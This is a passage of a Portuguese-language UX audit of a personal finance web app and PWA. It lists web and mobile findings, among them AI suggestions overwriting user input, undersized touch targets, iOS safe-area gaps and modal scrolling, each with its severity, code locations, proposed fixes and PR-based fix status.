- **Onde:** `FAF/RecurrenceSection.tsx:37` e `fin/FinancialAccountFormPage.tsx:58` (ambos `eyebrow="Passo 4"`), `:62` ("Passo 5" é o sexto bloco); `FAF/GeneralInfoSection.tsx` (em receber, 1º e 3º campos com rótulo "PAGADOR" — ver BUG-12).
- **Problema:** numeração errada; coluna esquerda com 2.400 px enquanto o resumo acaba em 890 px e não acompanha a rolagem nas capturas de página inteira.
- **Correção:** numerar por índice ou remover "Passo N"; rótulo "Pagadores adicionais"; recolher "Recorrência", "Rateio" e "Detalhes" por padrão; resumo `sticky top-24`. No PWA, ocultar a bottom nav nas rotas de formulário (barra fixa + nav ocupam ~165 px).
- **Evidência:** `a-contas-pagar-novo-desktop-full.png`, `a-contas-receber-novo-desktop.png`.

#### UX-W-20 — Conciliação de fatura: "Sugerir com IA" sobrescreve o que o usuário já preencheu
**Severidade:** MÉDIO · **Status:** Corrigido no PR #521 (`aplicarSugestaoIA` só preenche campos vazios e não troca rateios já definidos; sugestão e lote marcam `dirty`; recarregar mantém `dirty` se há rascunho não salvo) · **Origem:** features-c
- **Onde:** `features/conciliacao/ConciliacaoFaturaPage.tsx:38-44, 101, 129-143, 206-209`.
- **Problema:** o patch é aplicado sem checar se o campo tem valor; `rateios` vira um único rateio; nem a sugestão nem o lote marcam `dirty`; `recarregarSessao` zera `dirty` com rascunhos não salvos.
- **Impacto:** 10 linhas ajustadas à mão são reescritas e o rateio duplo vira um só; o aviso de saída não protege.
- **Correção:** aplicar sugestão só em campos vazios (regra de `applySmartFill`); `setDirty(true)` nos dois caminhos.

#### UX-W-21 — Conciliação de fatura: "Conciliar selecionados" age sobre itens de páginas não visíveis
**Severidade:** MÉDIO · **Status:** Corrigido no PR #521 (confirmação quando a seleção inclui itens de outras páginas, com contagem por página; após o lote vai para a página do primeiro erro e mostra resumo de sucesso/erro) · **Origem:** features-c
- **Onde:** `features/conciliacao/ConciliacaoFaturaGrid.tsx:21-27, 36-37, 50-53, 71, 181, 209-211`.
- **Problema:** seleção global em lista paginada de 25, com pré-seleção automática.
- **Impacto:** "Conciliar selecionados (41)" confirma vínculos das páginas 2 e 3 sem terem sido vistos; erros dessas páginas ficam fora da vista (se todos falharem, nenhum feedback).
- **Correção:** resumo antes de confirmar ("X nesta página, Y em outras") e, após o lote, ir à página do primeiro erro.

#### UX-W-22 — Conciliação bancária: usuário confirma sugestão às cegas e não tem alternativa a ela
**Severidade:** MÉDIO · **Status:** Corrigido no PR #524 (sugestão e vínculo vêm no item — `sugestaoMovimentacao`/`movimentacaoVinculada` com data, valor, descrição e situação —, sem buscar as movimentações da conta; a busca só acontece em "Escolher". Novo "Criar lançamento" no item pendente: descrição, quem recebeu/pagou, forma de pagamento sem cartões, rateio por conta gerencial que precisa somar o valor do item, responsável e observação opcionais; débito vira conta a pagar paga e crédito conta a receber recebida, já conciliadas. Antes: PR #521) · **Origem:** features-c
- **Onde:** `features/conciliacao/ConciliacaoDetailPage.tsx:108-123, 128-161`; `types/conciliacao.ts:17-20`.
- **Problema:** a sugestão traz só `movimentacaoId` e `score` ("82% Movimentação sugerida" sem descrição/valor/data); item sem sugestão só pode ser ignorado; `pagination={false}` com extratos de centenas de linhas.
- **Impacto:** vínculo com movimentação não vista; itens sem sugestão viram "Ignorado", esvaziando a conciliação.
- **Correção:** descrição/valor/data na sugestão; seletor manual de movimentação; "criar lançamento a partir deste item".

#### UX-W-23 — Revisão de importação WhatsApp: tabela de 1.866 px, um item por vez, payload abre fora da vista
**Severidade:** MÉDIO · **Status:** Corrigido no PR #524 ("Baixar original" quando há `caminhoArquivo`: download autenticado de `GET /importacoes-whatsapp/{id}/documento`; arquivo removido pela retenção de 90 dias vira aviso com a explicação do backend. Antes: PR #521 com cards, lote, payload em diálogo e confirmações) · **Origem:** features-c
- **Onde:** `features/importacoes-whatsapp/ImportacaoWhatsappDetailPage.tsx:777-1059` (larguras 64+78+132+520+980+92), `:465, 1002, 1037` (`saving` global), `:1064-1077`, `:566-573`, `:579`.
- **Problema:** (1) inutilizável no celular (rolagem horizontal de ~5 telas); (2) um clique e uma ida ao servidor por item, com todos os botões girando; sem "confirmar todos"; (3) "Ver payload bruto" renderiza no fim da página; (4) "Reprocessar IA" e "Reabrir para edição" sem confirmação; (5) erro no topo, longe da linha; (6) não há como ver o documento original.
- **Impacto:** fatura com 80 compras = 80 cliques + 80 respostas com o detalhe completo.
- **Correção:** cards empilhados (como `ConciliacaoFaturaGrid`), ação em lote, payload em Modal/Drawer, confirmação nas ações destrutivas, link para o arquivo original.

#### UX-W-24 — `isPwa()` usado como sinônimo de "celular" para escolher o layout do relatório
**Severidade:** MÉDIO · **Status:** Corrigido no PR #520 (`prefersCompactReport()` por largura de tela em todas as telas; `isPwa()` só no download do iOS) · **Origem:** ui-base
- **Onde:** `shared/export/isPwa.ts:1-6`; usado em 8 telas (`fin/FinancialAccountListPage.tsx:670`, `fin/FaturasPage.tsx:290`, `fin/FaturaDetailPage.tsx:232` etc.); cópia local em `fin/MovimentacoesPage.tsx:50`.
- **Problema/impacto:** PWA instalado no desktop recebe o relatório "mobile" retrato; celular no navegador recebe o paisagem A4.
- **Correção:** decidir por `matchMedia('(max-width: 1023px)')` ou `(pointer: coarse)`, renomear para `prefersCompactReport()` e remover a cópia local.

#### UX-W-25 — Modo "valor da parcela" não mantém a parcela ao mudar a quantidade
**Severidade:** BAIXO · **Status:** Corrigido no PR #520 · **Origem:** financeiro
- **Onde:** `FAF/TermsValueSection.tsx:65-80, 201-203`.
- **Problema/impacto:** parcela 100 em 3× (total 300), mudar para 5× mostra parcela 60.
- **Correção:** guardar a parcela digitada e recalcular o total quando `qtdParcelas` muda.

#### UX-W-26 — Controles mortos no dashboard
**Severidade:** BAIXO · **Status:** Corrigido no PR #510 ("Filtrar..." filtra os lançamentos recentes por descrição/natureza/tipo; coluna Status fixa "Confirmado" removida; "Detalhar" abre `/movimentacoes/{id}`; `rowKey` pelo `id`; botão "…" da Agenda, botão "Liquidar" nunca ligado das Pendências e `trend` dos KPIs removidos) · **Origem:** features-b
- **Onde:** `features/dashboard/components/DashboardTransactionList.tsx:86-90` (input "Filtrar..." sem estado), `:46-55` (Status sempre "Confirmado"), `:73` ("Detalhar" abre `/movimentacoes` sem id), `:97` (rowKey composto pode duplicar); `DashboardOperationalAgenda.tsx:25-27` (botão "…" sem ação nem `aria-label`); `DashboardPendingActions.tsx:11, 132-143` (`onLiquidar` nunca passado por `DashboardPage.tsx:233-236`; botão `opacity-0` fora de hover); `DashboardKpiGrid.tsx:10-13, 51-58` (`trend` nunca usado).
- **Correção:** remover ou ligar.

#### UX-W-27 — Textos sem acento, mojibake, enums crus e formatos numéricos divergentes
**Severidade:** BAIXO · **Status:** Corrigido no PR #521 (percentuais em pt-BR em Orçamento, Investimentos, Relatórios e dashboard; mojibake e acentos de cadastros/conciliação; rótulos de enums; `ColorPicker`/`BankIconPicker` com `aria-label`/`aria-pressed` e opção de limpar; "Novo cadastro" como rótulo neutro) · **Origem:** features-b, telas, core, financeiro, features-c, ui-base
- **Onde:**
  - Mojibake e sem acento: `features/cadastros/quick-add/QuickAddCartaoModal.tsx:107` ("4 Ãšltimos DÃ­gitos"), `:30, 34, 38, 88, 97`; `features/cadastros/schemas.ts:88-96` ("numerico"); `features/cadastros/PessoaResumoFinanceiroPage.tsx:26, 75`; `FAF/SummarySidebar.tsx:79-81, 90, 93, 126-128, 213-215, 224, 227, 482, 510, 694-695`; `services/http/api-client.ts:111` ("Falha na comunicacao"); `routes/route-definitions.tsx:302,309`; `features/conciliacao/ConciliacaoListPage.tsx:96,98`, `ConciliacaoDetailPage.tsx`, `NovaConciliacaoModal.tsx:77` ("Conciliacao", "Periodo", "Descricao", "Acoes"); `layouts/NeonLedgerLayout.tsx:167, 171, 174, 239, 241, 242` ("Espaco", "Nao foi possivel", "Espacos").
  - Enums crus: `features/cadastros/module-config.tsx:258, 390` ("Fisica", "Transferencia", "Debito" na tabela e no Excel), `:796` (filtro "Uso" com Sim/Não em vez de Lançável/Estrutural).
  - Formatos: "157.0% do orçamento consumido" (`features/orcamento/pages/OrcamentoPage.tsx:394`), "+0.00%" (`features/investimentos/InvestimentosPage.tsx:36`), "+0.0%" no dashboard; "R$ 18.820,50" no Fechamento vs "R$18.820,50" no resto; `features/relatorios/relatorios-helpers.ts:32, 50, 98` (moeda manual); `features/dashboard/components/DashboardAnomalies.tsx:37` ("2026-12" cru); "Dezembro De 2026" (`features/agenda/AgendaPage.tsx:240`, `capitalize`); plurais "3 categoria(s) estourou(aram)", "2 conta(s) vencida(s)", "3 item(ns)", "2 cartão(ões)".
  - Outros: `features/cadastros/MasterDataListPage.tsx:194` vs `MasterDataFormPage.tsx:603` ("Nova …" vs "Novo …"); `features/relatorios/RelatoriosPage.tsx:328` (Saldo atual sempre em tom "success", mesmo negativo); `features/cadastros/ColorPicker.tsx:27-37` e `BankIconPicker.tsx:54-66` (botões só com `title`, sem `aria-label`/`aria-pressed`; não há como limpar ícone/cor).
- **Correção:** `formatPercent` com `Intl.NumberFormat('pt-BR')`, um único `formatCurrency`, mapa de rótulos para enums, pluralização simples, correção de acentuação/encoding.
- **Evidência:** `a-orcamento-mobile.png`, `b-investimentos-mobile.png`, `a-fechamento-mobile.png`, `b-pessoas-desktop.png`, `b-formas-pagamento-desktop.png`.

#### UX-W-28 — Textos incorretos, invertidos ou de fases antigas
**Severidade:** BAIXO · **Status:** Corrigido no PR #521 (validade da chave de API, compra cancelada, AccessDenied, moeda estrangeira e cotação na importação, fuso na configuração LLM. Termos de uso do login: o texto foi removido junto com o novo fluxo de login) · **Origem:** features-c, core, telas
- **Onde:**
  - `features/investimentos/InvestimentosPage.tsx:633` e `features/planos/PlanosPage.tsx:497` — com o filtro ligado o botão diz "Ocultando encerrados/cancelados" quando está mostrando.
  - `features/seguranca/ApiKeysPage.tsx:137, 209` — com data escolhida: "Se não informar, a chave expira em 10/01/2027".
  - `features/compras-planejadas/RealizarCompraPlanejadaPage.tsx:362, 384-386` — compra cancelada mostra "Compra já realizada... convertida em lançamento financeiro".
  - `features/conciliacao/ConciliacaoListPage.tsx:102` — "Últimas 50 conciliações" numa lista paginada.
  - `pages/AccessDeniedPage.tsx:9` — "a autenticação ainda não foi habilitada nesta fase".
  - `pages/LoginPage.tsx:114-116` — "você concorda com os termos de uso" sem que existam termos.
  - `features/importacoes-whatsapp/ImportacaoWhatsappDetailPage.tsx:298-305` — moeda estrangeira e cotação formatadas como "R$".
  - `features/seguranca/ConfiguracaoLlmPage.tsx:10-13, 209` — data/hora em UTC sem indicar o fuso.
  - `routes/NotFoundPage.tsx:9` — "A base administrativa já está pronta, mas esta página ainda não existe" (resquício de scaffold).
- **Correção:** ajustes de texto.

#### UX-W-29 — Convite: sem `token` o spinner é infinito; após aceitar, "faça login novamente" com sessão ativa
**Severidade:** BAIXO · **Status:** Corrigido no PR #524 ("Gerar novo link e copiar" nos convites pendentes, só para administrador, com confirmação avisando que o link anterior deixa de valer; o novo link é copiado e exibido. Antes: PR #521) · **Origem:** features-c
- **Onde:** `features/familia/AceitarConvitePage.tsx:19-28, 54-66`; `features/familia/FamiliaPage.tsx:405-424, 438-442`.
- **Problema:** retorno antecipado sem `setLoading(false)`; após aceitar envia ao `/login` sem encerrar a sessão nem selecionar o novo espaço; o link do convite só aparece uma vez (sem "copiar link" nos pendentes) e "Link copiado" aparece mesmo se `clipboard.writeText` falhar.
- **Correção:** após aceitar, `selecionarWorkspace(familia.id)` + `applyTokenResponse` e ir ao dashboard; tratar falha de clipboard como em `features/seguranca/ApiKeysPage.tsx:91-100`.

#### UX-W-30 — `ErrorBoundary` e `RouteErrorPage` mostram `error.message` cru; boundary só na raiz
**Severidade:** BAIXO · **Status:** Corrigido no PR #520 (mensagem amigável, detalhe só em `import.meta.env.DEV`; `RouteErrorBoundary` em volta do conteúdo com reset por rota) · **Origem:** ui-base, core
- **Onde:** `components/ErrorBoundary.tsx:17-18, 40-42`; único uso em `App.tsx:10`; `routes/RouteErrorPage.tsx:15-16`.
- **Problema:** mensagens técnicas chegam ao usuário; um erro numa página derruba o shell; "Tentar novamente" re-renderiza a mesma árvore e não reseta ao trocar de rota.
- **Correção:** mensagem amigável fixa (detalhe só em `import.meta.env.DEV`); segundo boundary em volta do `<Outlet />` com `key={location.pathname}`.

#### UX-W-31 — `AttachmentsSection` fora do padrão visual e com loading que nunca aparece
**Severidade:** BAIXO · **Status:** Corrigido no PR #521 (`ConfirmDialog` danger, estados separados de confirmar/excluir, "Toque para anexar" no celular, erro amigável) · **Origem:** ui-base
- **Onde:** `components/attachments/AttachmentsSection.tsx:232-243` (`Modal` do antd em vez de `ConfirmDialog`), `:104-108` + `:224` (`setDeletingId(null)` logo após `mutate`), `:129-165` (`Dragger`: "arraste um arquivo" não se aplica ao celular; `accept` sem câmera), `:175` (erro técnico exposto).
- **Correção:** `ConfirmDialog` com `confirmVariant="danger"`; estados separados para "confirmando" e "excluindo"; "Toque para anexar" no mobile.

#### UX-W-32 — Investimentos desktop: coluna de ações cortada na borda direita
**Severidade:** BAIXO · **Status:** Corrigido no PR #521 (Investimentos em `AppDataTable` com largura fixa de ações; no celular, cards com condições em uma linha) · **Origem:** telas
- **Onde:** `features/investimentos/InvestimentosPage.tsx` (tabela própria, não usa `AppDataTable`).
- **Correção:** migrar para `AppDataTable` ou largura fixa na última coluna e `min-width:0` nas demais.
- **Evidência:** `b-investimentos-desktop.png`.

#### UX-W-33 — Seletor de espaço vazio no header desktop
**Severidade:** BAIXO · **Status:** Corrigido no PR #520 (seletor de espaço saiu do header; "Trocar de espaço" só aparece com mais de um espaço) · **Origem:** telas
- **Onde:** `layouts/NeonLedgerLayout.tsx:217-232`.
- **Problema:** quando `listarMinhasParticipacoes` falha ou retorna vazio (caso do modo Development), fica um select vazio de 220 px; com um único espaço ocupa lugar sem utilidade.
- **Correção:** ocultar quando `participacoes.length <= 1`.
- **Evidência:** todas as capturas desktop.

#### UX-W-34 — Pequenos pontos de consistência no módulo financeiro
**Severidade:** BAIXO · **Status:** Corrigido no PR #521 (competências 24 meses para trás e 12 à frente; filtros do export em pt-BR; `recebedorNome` como responsável na conta a receber) · **Origem:** financeiro
- **Onde:** `fin/FaturasPage.tsx:53-65` (competências só dos últimos 24 meses, sem meses futuros — faturas abertas de parcelas futuras não são filtráveis), `:232` (exporta datas em ISO); `fin/MovimentacaoDetailPage.tsx:216-223` (em conta a receber, "Responsável" e "Pagador" mostram o mesmo `pagadorNome`); `fin/FaturaDetailPage.tsx:305-313` (`<Link><Button>` aninha interativos).
- **Correção:** incluir competências futuras; datas em pt-BR no export; `recebedorNome` no campo certo; `Button` como link.

### 3.8 Layout e UX — Mobile / PWA

#### UX-M-01 — FAB de lançamento rápido cobre valores, badges e ações no mobile
**Severidade:** ALTO · **Status:** Corrigido no PR #500 (ação "Lançar" no centro da bottom nav; FAB removido) · **Origem:** telas
- **Onde:** `layouts/NeonLedgerLayout.tsx:391-393` (FAB `fixed bottom-24 right-4`); `main` com `pb-28` (`:370`).
- **Problema:** o FAB de 56 px fica fixo sobre a coluna direita, onde as listas colocam valor, status e ícones de ação; só é ocultado em `/(contas-pagar|contas-receber|faturas)/<id>`.
- **Impacto:** usuário tenta tocar em "Inativar"/"Editar"/"Revisar" e abre o lançamento rápido; valores parcialmente ilegíveis.
- **Correção:** mover a ação para o centro da bottom nav (ver PROD-08), eliminando o FAB; alternativa barata: ocultar quando a página tem barra de ação própria e ao rolar para baixo. No desktop nada muda (a ação já está no header).
- **Evidência:** `a-dashboard-mobile.png`, `a-contas-pagar-mobile.png`, `a-contas-receber-mobile.png`, `a-fechamento-mobile.png`, `b-investimentos-mobile.png`, `b-contas-bancarias-mobile.png`, `b-pessoas-mobile.png`, `b-alertas-mobile.png`, `x-visoes-aberto-mobile.png`.

#### UX-M-02 — Bottom nav: "Pagar" e "Receber" nunca ficam ativos; "Espaços" usa ícone de menu
**Severidade:** ALTO · **Status:** Corrigido no PR #500 (ativo pela rota + `aria-current`; "Faturas"; item "Espaços" removido da barra — o 5º item "Mais" de PROD-08 não foi feito) · **Origem:** telas (ALTO), ui-base (MÉDIO)
- **Onde:** `layouts/NeonLedgerLayout.tsx:93-102` (`selectedKey`), `:512-537`; `constants/navigation.ts:32` (`/contas-pagar` e `/contas-receber` são aliases de `/movimentacoes`).
- **Problema:** `selectedKey` resolve `/contas-pagar` para `/movimentacoes` e a bottom nav compara `item.to === selectedKey` — nunca verdadeiro. O 5º item tem ícone `menu` e rótulo "Espaços" mas leva a `/familia`; "Cartões" leva a `/faturas` (no menu lateral "Cartões" é o cadastro).
- **Impacto:** nas duas telas mais usadas nenhum item fica destacado; "≡ Espaços" parece o menu; 20+ rotas só são alcançáveis pelo botão de 36 px no canto superior esquerdo. O teste `NeonLedgerLayout.test.tsx:235` só verifica que o link Home existe.
- **Correção:** comparar por prefixo de `location.pathname`; `aria-current="page"`; 5º item "Mais" abrindo o drawer; renomear "Cartões" para "Faturas".
- **Evidência:** `a-contas-pagar-mobile.png`, `a-contas-receber-mobile.png` vs `a-dashboard-mobile.png`, `a-faturas-mobile.png`.

#### UX-M-03 — Dashboard mobile tem ~9 telas de altura e o primeiro número só aparece em y≈650
**Severidade:** ALTO · **Status:** Corrigido no PR #507 para o celular (< 768 px: de ~10 para ~4 telas no mesmo cenário de dados; KPIs em y≈250; controles em uma linha; alertas compactos; seções secundárias recolhidas por padrão). Os pontos de desktop (Pendências órfã, vazio em "Faturas em aberto", scroll interno, badges) seguem abertos · **Origem:** telas
- **Onde:** `features/dashboard/pages/DashboardPage.tsx` e `features/dashboard/components/`; cabeçalho em `layouts/NeonLedgerLayout.tsx:374-385`.
- **Problema:** antes do primeiro KPI há header, eyebrow + título, select de conta, seletor de mês, "Exportar PDF" e dois alertas altos; depois, 15 blocos em coluna única (7.478 px com dados; 5.549 px vazio), dois deles em texto corrido sem estrutura de card. No desktop (4.389 px): "Pendências" ocupa sozinho 1/3 de uma linha, "Faturas em aberto" tem ~350 px de vazio, "Lançamentos recentes" corta a lista com scroll interno e badges quebram em duas linhas.
- **Correção:** PWA — uma linha de controles (mês + ícone de exportar; filtro de conta em sheet), KPIs logo abaixo do título em carrossel ou grade 2x2, alertas colapsados em chip, seções secundárias recolhidas ou em abas. Web — grade de 12 colunas com Pendências ao lado de Cash Pulse/Agenda, altura por conteúdo, `white-space: nowrap` nos badges.
- **Evidência:** `a-dashboard-mobile.png`, `a-dashboard-mobile-full.png`, `empty-dashboard-mobile-full.png`, `a-dashboard-desktop-full.png`.

#### UX-M-04 — Alvos de toque abaixo de 44 px em ações frequentes
**Severidade:** ALTO · **Status:** Corrigido no PR #521 (além dos PRs #500/#507: ImportarFatura, modais de planos/investimentos, chat, seletores de cor/ícone e menu de ações dos cards com 44 px. A alça de recolher da sidebar existe só no desktop) · **Origem:** telas (ALTO), ui-base, financeiro
- **Onde:** `components/data/IconActionButton.tsx:26` (28×28: Liquidar, Editar, Detalhar, Inativar); `layouts/NeonLedgerLayout.tsx:197` (hambúrguer 36×36), `:259` (Sair 36×36), `:274-281` (alça de recolher com 16 px); `components/layout/FilterCard.tsx:22` (36 px); toggles 44×24 e switches de 20 px (`components/quick-launch/QuickLaunchButton.tsx:1142-1153, 1212-1223`); remover chip/pagador com 14 px (`FAF/ResponsaveisChipsSection.tsx:137`, `QuickLaunchButton.tsx:995`); alternador ÷/× (`FAF/TermsValueSection.tsx:174-190`); "×" de limpar busca (`fin/MovimentacoesPage.tsx:505-510`); setas de mês da Agenda 26×36; links "Ver todas" com 16 px de altura.
- **Problema:** "Liquidar" e "Editar" têm 28 px e ficam a ~8 px uma da outra; vários alvos abaixo de 24 px (mínimo WCAG 2.2).
- **Impacto:** liquidar a conta errada, abrir edição por engano, logout acidental.
- **Correção:** `min-w-11 min-h-11` nos `IconActionButton` em `max-lg` (o wrapper de `AppDataTable.tsx:501,596` já reserva 44 px), gap ≥ 8 px, hambúrguer 44 px, chip-remover com 24 px+. No desktop, 28 px é aceitável com mouse.
- **Evidência:** `a-contas-pagar-mobile-full.png`, `sheet-m-06.png`, `sheet-m-08.png`, `_report-a-mobile.json`, `_report-b-mobile.json`.

#### UX-M-05 — Modais que não rolam em telas pequenas (quick-add, plano, `ConfirmDialog`)
**Severidade:** ALTO · **Status:** Corrigido no PR #521 (modais de plano e investimento com overlay rolável e `max-h-[90dvh]`) · **Origem:** features-b (ALTO), features-c (MÉDIO), ui-base
- **Onde:** `features/cadastros/quick-add/QuickAddModal.tsx:46-47` (trava scroll do body), `:112-120` (overlay `fixed inset-0 flex items-center` sem `overflow-y-auto`, diálogo sem `max-h`); `features/cadastros/quick-add/QuickAddCartaoModal.tsx:96-155`; `features/planos/PlanosPage.tsx:142-143` (compare com `features/investimentos/InvestimentosPage.tsx:151`); `components/feedback/ConfirmDialog.tsx:95,103` (sem `max-height`/`overflow`); `components/forms/FormPrimitives.tsx:96` (`max-h-[calc(100vh-8rem)]`).
- **Problema:** o conteúdo do modal de cartão (5 campos + seletor de ícone + seletor de cor + 2 botões) e o do plano (~8 campos + dois cards) passam da altura de um celular, sem área rolável.
- **Impacto:** "Cancelar/Confirmar" ficam fora da tela e o topo é cortado; não dá para concluir o cadastro (vale também para Conta bancária com teclado aberto). Conclusão a partir das classes CSS; não testado em dispositivo.
- **Correção:** `overflow-y-auto` no overlay + `max-h-[calc(100dvh-2rem)] overflow-y-auto` no diálogo com rodapé fixo; `max-h-[90dvh] overflow-y-auto` em plano e `ConfirmDialog`; ou migrar os modais caseiros para `QuickAddModal`.

#### UX-M-06 — PWA iOS: header fixo sem `safe-area-inset-top` com status bar translúcida; barra fixa sem safe-area inferior
**Severidade:** ALTO · **Status:** Corrigido no PR #507 (variáveis `--safe-*` e utilities `pt-safe`/`pb-safe`/`*-safe-N` em `theme.css`; aplicadas no header, `main`, sidebar, drawer, bottom nav, sheet de filtros, barra fixa do formulário, `PwaUpdateBanner` e modais centrais). Não verificado em iPhone com notch nem em PWA instalada · **Origem:** ui-base, financeiro
- **Onde:** `/index.html:5` (`viewport-fit=cover`), `:13` (`apple-mobile-web-app-status-bar-style: black-translucent`); `layouts/NeonLedgerLayout.tsx:190` (nav `fixed top-0 … py-4`), `:295`, `:371`, drawer `:402-403`; `styles/theme.css:121-129` (só há helpers lateral e inferior); `FAF/SummarySidebar.tsx:473` (barra fixa em `bottom: 72px` sem `env(safe-area-inset-bottom)`); `components/layout/FilterCard.tsx` (rodapé `pb-6` sem safe-area).
- **Problema:** com `black-translucent` + `viewport-fit=cover` o conteúdo ocupa a área da status bar/notch; header, drawer e modais (`fixed inset-0`) começam em y=0.
- **Impacto:** em iPhone com notch, relógio/bateria sobrepõem logo, hambúrguer, avatar e Sair (não verificado em dispositivo; consequência direta das metas).
- **Correção:** `--safe-top: env(safe-area-inset-top, 0px)`; header com `padding-top: calc(1rem + var(--safe-top))`; `--header-h` em sidebar/main/drawer/modais; safe-area inferior na bottom nav, sheets, FAB e barra fixa do formulário.

#### UX-M-07 — Modal de lançamento rápido: botões de ação fora da área visível; `100vh` com teclado
**Severidade:** MÉDIO · **Status:** Corrigido no PR #521 (cabeçalho e tipo fixos no topo; no celular o sheet acompanha o teclado pelo `visualViewport`) · **Origem:** telas, ui-base
- **Onde:** `components/quick-launch/QuickLaunchButton.tsx:787-796` (`fixed inset-0 … px-4 py-6`, `max-h-[calc(100vh-3rem)]`, rodapé dentro da área rolável).
- **Problema:** `100vh` no iOS/Android inclui a área atrás das barras e do teclado; outros modais do projeto já usam `dvh` (`fin/LiquidarModal.tsx:138`, `fin/ReembolsoModal.tsx:128`).
- **Impacto:** o fluxo mais frequente do app exige rolar o modal para achar "Lançar", em notebook 1440x900 e no celular.
- **Correção:** rodapé `sticky bottom-0` com fundo sólido fora do contêiner rolável; no mobile, sheet de tela cheia (`h-dvh`, cabeçalho e rodapé fixos, `padding-bottom: env(safe-area-inset-bottom)`); campos de 56 px para 48 px.
- **Evidência:** `x-modal-quicklaunch-desktop.png`, `x-modal-quicklaunch-mobile.png`.

#### UX-M-08 — Cabeçalho de página gasta ~190 px no mobile e repete o título
**Severidade:** MÉDIO · **Status:** Corrigido no PR #521 (títulos internos removidos de Conciliação, Fechamento, ApiKeys, LLM e PessoaResumo) · **Origem:** telas, ui-base (proposta web 4)
- **Onde:** `layouts/NeonLedgerLayout.tsx:374-385` (eyebrow fixo "Inteligência financeira" + `h1`); títulos internos em `features/conciliacao/ConciliacaoListPage.tsx:96`, `features/fechamento/FechamentoPage.tsx`, `features/seguranca/ApiKeysPage.tsx`, `features/seguranca/ConfiguracaoLlmPage.tsx`, `features/agenda/AgendaPage.tsx:240`, `features/cadastros/PessoaResumoFinanceiroPage.tsx:103`.
- **Problema:** o eyebrow é idêntico em todas as telas; seis páginas renderizam um segundo título igual ao do shell (dois `h1` em Conciliação).
- **Impacto:** conteúdo útil começa em y≈190 no mobile.
- **Correção:** remover o eyebrow (ou trocar pelo breadcrumb); no mobile, título da página no lugar do logotipo (203 px) e eliminar os títulos internos duplicados.
- **Evidência:** `a-fechamento-mobile.png`, `b-api-keys-mobile.png`, `b-seguranca-llm-mobile.png`, `a-conciliacoes-mobile.png`, `a-agenda-mobile.png`.

#### UX-M-09 — Chat do agente: área de digitação espremida, conversa sem altura útil e tabelas que estouram o balão
**Severidade:** MÉDIO · **Status:** Corrigido no PR #521 (altura medida pela posição real do chat até a barra inferior; compositor fixo; balões `max-w-[90%]`; tabelas em contêiner rolável; sem id da sessão) · **Origem:** telas (MÉDIO), features-c (BAIXO)
- **Onde:** `features/agente/AgenteChatPage.tsx:108` (`h-full` sem pai com altura), `:110, 138, 184` (`px-6`, `max-w-[75%]`), `:117` (id da sessão em `font-mono`), `:284-312`; `styles/theme.css:3098-3103` (`.agent-markdown table { width: 100% }` sem contêiner rolável).
- **Problema:** no mobile o `textarea` fica com ~160 px (placeholder em 5 linhas); a conversa não ocupa a tela (metade inferior vazia e coberta pelo FAB); cabeçalho mostra "#c7d210"; no desktop o input fica no meio da página; tabela de 4 colunas vaza do balão em 360 px.
- **Correção:** `height: calc(100dvh - header - bottomnav)`, lista `flex-1 overflow-y-auto`, compositor fixo embaixo com textarea `flex-1` e botão de enviar com ícone (44 px), sugestões como chips roláveis, FAB oculto nessa rota, remover o id; `components.table` em `<div class="overflow-x-auto">`; `max-w-[90%] px-3` em telas pequenas.
- **Evidência:** `b-agente-chat-mobile.png`, `x-chat-mensagem-mobile.png`, `b-agente-chat-desktop.png`, `x-chat-mensagem-desktop.png`.

#### UX-M-10 — Alertas com botão de ação espremem o texto em uma coluna de ~90 px
**Severidade:** MÉDIO · **Status:** Corrigido no PR #521 (alertas com ação empilham texto e botão abaixo de `sm`) · **Origem:** telas
- **Onde:** `features/agente/WhatsappVinculoPage.tsx:57-66`; `features/familia/FamiliaPage.tsx:~322`.
- **Problema:** o `action` do `Alert` fica na mesma linha do texto em 390 px (uma palavra por linha; título do card truncado em "Meus...").
- **Correção:** empilhar (`flex-col`) abaixo de `sm`, botão em largura total sob o texto. (Texto que expõe infraestrutura: SEG-02.)
- **Evidência:** `b-agente-whatsapp-mobile.png`, `b-familia-mobile.png`.

#### UX-M-11 — Agenda mobile: única tela com overflow horizontal
**Severidade:** MÉDIO · **Status:** Corrigido no PR #507 (linha com `flex-wrap`, seletor de mês flexível, setas e botões com 44 px no celular) · **Origem:** telas, features-c
- **Onde:** `features/agenda/AgendaPage.tsx:245-294` (linha `flex items-center gap-2` sem `flex-wrap`: dois botões de 36 px, DateInput de 180 px, "Hoje", "XLSX", "PDF" ≈ 470 px).
- **Problema:** a linha não quebra (`scrollWidth` 576 em viewport de 390); "Hoje/XLSX/PDF" ficam inacessíveis porque o `overflow-x: hidden` global esconde.
- **Correção:** `flex-wrap` ou XLSX/PDF em menu "⋯"; setas de mês com 44 px.
- **Evidência:** `a-agenda-mobile.png`, `empty-agenda-mobile.png`.

#### UX-M-12 — PWA: instalabilidade e detalhes de plataforma
**Severidade:** MÉDIO · **Status:** Corrigido no PR #521 (quatro capturas reais em JPEG no manifesto, duas `narrow` e duas `wide`, fora do precache; teste confere as dimensões) · **Origem:** telas (MÉDIO), core (BAIXO), ui-base (proposta PWA 6)
- **Onde:** `/index.html:15` (`apple-touch-icon` em SVG; iOS exige PNG 180×180); `/public/manifest.json:8` (`orientation: portrait-primary`), `:25-30` (`icon-maskable-512.png` byte a byte igual a `icon-512.png`, sem zona de segurança), `:37-42` (SVG declarado como `any` e `maskable`); `short_name: "CF"` e `apple-mobile-web-app-title: "CF"`; manifesto sem `id` e sem `screenshots`; `theme-color` fixo.
- **Impacto:** no iPhone o atalho fica com captura de tela ou ícone genérico e o nome "CF"; no Android o ícone adaptativo pode cortar o desenho; tablets ficam travados em retrato; sem ficha de instalação rica.
- **Correção:** PNG 180×180; maskable com padding de ~20% e remoção da entrada SVG maskable; remover `orientation`; `short_name: "Finanças"`; `id: "/"`, `display_override: ["standalone"]`, `categories`, 2 screenshots (um `form_factor: "wide"`), atalho "Lançamento rápido" (`/dashboard?lancar=1`); `scripts/check-pwa-assets.mjs` pode ganhar o teste "maskable ≠ any". (Fontes/ícones offline: PERF-07.)

#### UX-M-13 — `PwaUpdateBanner` cobre a bottom nav e recarrega por timer
**Severidade:** MÉDIO · **Status:** Corrigido no PR #507 e no PR #520 (`z-[60]` abaixo dos modais, checagem a cada 20 min e ao voltar ao app, reload só como fallback) · **Origem:** ui-base
- **Onde:** `components/pwa/PwaUpdateBanner.tsx:23` (`fixed bottom-4 … z-[2000]`), `:13` (`setInterval` de 60 s sem cleanup), `:32-35` (`updateServiceWorker(true)` + `setTimeout(reload, 2000)`).
